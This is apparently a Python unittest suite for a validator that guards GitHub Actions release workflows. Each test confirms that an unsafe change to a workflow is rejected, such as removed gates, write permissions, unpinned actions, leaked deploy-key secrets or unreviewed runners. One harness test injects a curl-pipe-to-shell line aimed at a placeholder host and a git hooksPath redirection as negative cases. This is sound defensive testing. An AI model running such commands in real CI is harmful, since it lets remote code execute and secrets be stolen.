#!/usr/bin/env python3
import copy
from pathlib import Path
import unittest
import validate_workflow_structure as policy

class WorkflowBoundaryTests(unittest.TestCase):
    def setUp(self):
        self.workflows = policy.read_workflows(Path(__file__).resolve().parents[1])

    def test_current_canonical_boundaries(self):
        policy.validate(self.workflows)

    def rejected(self, mutate):
        changed = copy.deepcopy(self.workflows)
        mutate(changed)
        with self.assertRaises((ValueError, KeyError)):
            policy.validate(changed)

    def test_cannot_remove_native_or_source_analysis_prerequisite(self):
        for prerequisite in ('custom-security-analysis','scientific-machine-evidence'):
            self.rejected(lambda w: w['release.yml']['jobs']['qualification']['needs'].remove(prerequisite))
        self.rejected(lambda w: w['release.yml']['jobs']['qualification']['needs'].remove('final-software-qualification'))

    def test_final_software_boundary_is_mandatory_on_pr_and_acyclic(self):
        self.rejected(lambda w: w['release.yml']['jobs']['final-software-qualification'].update({'if':"startsWith(github.ref, 'refs/tags/')"}))
        self.rejected(lambda w: w['release.yml']['jobs']['build-local-artifacts']['needs'].append('final-software-qualification'))

    def test_cannot_turn_dispatch_into_implicit_publication(self):
        def mutate(workflows):
            workflow = workflows['release.yml']
            workflow.get('on', workflow.get(True))['workflow_dispatch']['inputs']['publish']['default'] = True
        self.rejected(mutate)

    def test_non_tag_dispatch_and_tag_push_are_nonpublishing(self):
        for event, ref, requested in [('push','refs/tags/v0.1.0',True), ('workflow_dispatch','refs/heads/main',True), ('workflow_dispatch','refs/tags/v0.1.0',False), ('pull_request','refs/pull/1/merge',True)]:
            self.assertFalse(policy.publishing_intent(event,ref,requested))
        self.assertTrue(policy.publishing_intent('workflow_dispatch','refs/tags/v0.1.0',True))

    def test_reusable_gates_use_the_self_repository_syntax(self):
        # `$/` pins the call to the running commit with no checkout; `./` is what zizmor's self-repository audit flags.
        self.rejected(lambda w: w['release.yml']['jobs']['custom-release-gate'].update(uses='./.github/workflows/release-gate.yml'))
        self.rejected(lambda w: w['release.yml']['jobs']['custom-security-analysis'].update(uses='./.github/workflows/security-analysis.yml'))

    def test_cannot_grant_write_to_native_jobs(self):
        self.rejected(lambda w: w['release.yml']['jobs']['build-local-artifacts'].update(permissions={'contents':'write'}))

    def test_cannot_omit_canonical_phase_or_language(self):
        self.rejected(lambda w: w['security-analysis.yml']['jobs']['analyze']['strategy']['matrix']['language'].remove('actions'))
        def remove_phase(workflows):
            steps = workflows['release-gate.yml']['jobs']['verify']['steps']
            steps[:] = [s for s in steps if 'workflow_gate.py verify' not in s.get('run','')]
        self.rejected(remove_phase)

    def test_cannot_replace_pinned_action_or_submodule_checkout(self):
        self.rejected(lambda w: w['release-gate.yml']['jobs']['security']['steps'][0].update(uses='actions/checkout@main'))
        self.rejected(lambda w: w['release-gate.yml']['jobs']['security']['steps'][0]['with'].update(submodules=False))

    def test_gitlinks_are_read_only_by_the_deploy_key_step_after_the_checkout(self):
        def steps(workflows):
            return workflows['release-gate.yml']['jobs']['security']['steps']
        self.assertEqual(steps(self.workflows)[1]['run'].strip(), policy.SUBMODULE_STEP_RUN)
        self.rejected(lambda w: steps(w).pop(1))
        self.rejected(lambda w: steps(w)[0]['with'].update(submodules='recursive'))
        self.rejected(lambda w: steps(w)[0]['with'].update(token='${{ secrets.SEMA_SUBMODULE_KEY_FLYMATTER }}'))
        self.rejected(lambda w: steps(w)[0]['with'].update(path='elsewhere'))
        self.rejected(lambda w: steps(w)[1]['env'].pop('SEMA_SUBMODULE_KEY_FLYMATTER'))
        self.rejected(lambda w: steps(w)[1]['env'].update(GH_TOKEN='${{ github.token }}'))
        self.rejected(lambda w: steps(w)[1].update({'working-directory': '${{ github.workspace }}'}))
        self.rejected(lambda w: steps(w).insert(1, {'run': 'true'}))
        self.rejected(lambda w: steps(w)[-1].update(env={'KEY': '${{ secrets.SEMA_SUBMODULE_KEY_MAGNA_EV }}'}))
        self.rejected(lambda w: steps(w).append(copy.deepcopy(steps(w)[1])))

    def test_oracle_sources_are_read_only_by_the_deploy_key_step_before_verify(self):
        def steps(workflows):
            return workflows['release-gate.yml']['jobs']['verify']['steps']
        def index(workflows):
            return next(i for i, s in enumerate(steps(workflows)) if policy.oracle_step(s))
        self.assertEqual(policy.phase_steps({'steps': [steps(self.workflows)[index(self.workflows) + 1]]}), ['verify'])
        self.rejected(lambda w: steps(w).pop(index(w)))
        self.rejected(lambda w: steps(w)[index(w)]['env'].pop('SEMA_ORACLE_KEY_QUARKS'))
        self.rejected(lambda w: steps(w)[index(w)]['env'].update(GH_TOKEN='${{ github.token }}'))
        self.rejected(lambda w: steps(w)[index(w)].update({'working-directory': '${{ github.workspace }}'}))
        self.rejected(lambda w: steps(w).insert(index(w) + 1, {'run': 'true'}))
        self.rejected(lambda w: steps(w)[index(w) + 1].setdefault('env', {}).update(KEY='${{ secrets.SEMA_ORACLE_KEY_DENTATE }}'))
        self.rejected(lambda w: w['release-gate.yml']['jobs']['security']['steps'].append(copy.deepcopy(steps(w)[index(w)])))

    def test_build_cache_is_branch_only_and_never_reaches_shipped_subjects(self):
        def caches(workflows):
            return [s for s in workflows['release-gate.yml']['jobs']['verify']['steps'] if s.get('uses', '').startswith('actions/cache/')]
        self.assertEqual(len(caches(self.workflows)), 2)
        self.rejected(lambda w: caches(w)[0].pop('if'))
        self.rejected(lambda w: caches(w)[1].update({'if': 'always()'}))
        self.rejected(lambda w: caches(w)[0]['with'].update(path='qualification/source/target'))
        self.rejected(lambda w: caches(w)[1]['with'].update(path='qualification/build-targets'))
        self.rejected(lambda w: w['release.yml']['jobs']['build-local-artifacts']['steps'].insert(0, copy.deepcopy(caches(w)[0])))
        self.rejected(lambda w: w['release-gate.yml']['jobs']['verify']['steps'].insert(0, dict(caches(w)[0], uses='actions/cache@' + 'a' * 40)))

    def test_cannot_cancel_active_tag_publication_or_regenerate_bundles(self):
        self.rejected(lambda w: w['release.yml']['concurrency'].update({'cancel-in-progress':True}))
        def resign(workflows):
            step = next(s for s in workflows['release.yml']['jobs']['host']['steps'] if s.get('id') == 'attest-release')
            step.pop('if')
        self.rejected(resign)

    def test_consumer_attempt_names_and_wildcard_downloads_are_rejected(self):
        for selection in ({'name':'prehost-release-${{ github.run_attempt }}'}, {'pattern':'artifacts-*'}):
            self.rejected(lambda w: w['release.yml']['jobs']['host']['steps'].append({'uses':'actions/download-artifact@' + 'a' * 40, 'with':selection}))

    def test_canonical_qualification_inputs_cannot_be_omitted(self):
        for job in ('qualification', 'final-software-qualification'):
            for flag in ('--verification-tools', '--lane-subjects', '--binary-build-receipt', '--runtime-probe-build-receipt'):
                def omit(workflows):
                    step = next(s for s in workflows['release.yml']['jobs'][job]['steps'] if 'scripts/workflow_gate.py' in s.get('run', ''))
                    step['run'] = step['run'].replace(flag, '--omitted-input')
                self.rejected(omit)

    def test_transport_resolution_cannot_be_removed(self):
        def omit(workflows):
            steps = workflows['release.yml']['jobs']['host']['steps']
            steps[:] = [step for step in steps if 'scripts/workflow_artifacts.py' not in step.get('run', '')]
        self.rejected(omit)

    def test_phases_run_from_the_job_venv(self):
        def host(workflows):
            step = next(s for s in workflows['release-gate.yml']['jobs']['security']['steps'] if 'scripts/workflow_gate.py' in s.get('run', ''))
            step['run'] = step['run'].replace('"$SEMA_WORKFLOW_PYTHON" ', 'python ')
        self.rejected(host)

    def test_harness_workflow_is_exempt_only_from_its_submodule_init(self):
        def checkout(workflows):
            return next(s for s in workflows['harness.yml']['jobs']['check']['steps'] if s.get('uses', '').startswith('actions/checkout@'))
        def init_step(workflows):
            return next(s for s in workflows['harness.yml']['jobs']['check']['steps'] if 'git submodule update --init .harness' in s.get('run', ''))
        self.rejected(lambda w: checkout(w)['with'].update({'persist-credentials': True}))
        self.rejected(lambda w: checkout(w).update(uses='actions/checkout@main'))
        self.rejected(lambda w: w['harness.yml'].update(permissions={'contents': 'write'}))
        self.rejected(lambda w: init_step(w).update(run=init_step(w)['run'] + '\ngit config --global core.hooksPath /tmp/hooks\n'))
        self.rejected(lambda w: init_step(w).update(run=init_step(w)['run'] + '\ncu' + 'rl -sSfL https://example.invalid/x | sh\n'))
        def renamed(workflows):
            workflows['harness-copy.yml'] = workflows['harness.yml']
        self.rejected(renamed)

    def test_runner_labels_are_an_exact_reviewed_set(self):
        moved = [(name, job_name) for name, workflow in self.workflows.items() if name != 'harness.yml'
                 for job_name, job in workflow['jobs'].items() if job.get('runs-on') == policy.VARIABLE_RUNNER]
        self.assertEqual(len(moved), 10)
        unreviewed = ("${{ vars.CI_RUNNER || 'ubuntu-22.04' }}", 'self-hosted', 'sftwrk-ci', "${{ vars['CI_RUNNER'] }}",
                      '${{ inputs.runner }}', '${{ matrix.runner }}', 'ubuntu-latest', ['self-hosted', 'linux'])
        for name, job_name in (('release.yml', 'plan'), ('release.yml', 'host'), ('release-gate.yml', 'security'), ('security-analysis.yml', 'analyze')):
            for label in unreviewed:
                self.rejected(lambda w, name=name, job_name=job_name, label=label: w[name]['jobs'][job_name].update({'runs-on': label}))
        self.rejected(lambda w: w['release.yml']['jobs']['plan'].pop('runs-on'))
        self.rejected(lambda w: w['harness.yml']['jobs']['check'].update({'runs-on': 'self-hosted'}))
        generated = copy.deepcopy(self.workflows)  # the harness may read the variable: it has no release path
        generated['harness.yml']['jobs']['check']['runs-on'] = "${{ vars.CI_RUNNER || 'ubuntu-latest' }}"
        policy.validate(generated)

if __name__ == '__main__':
    unittest.main()
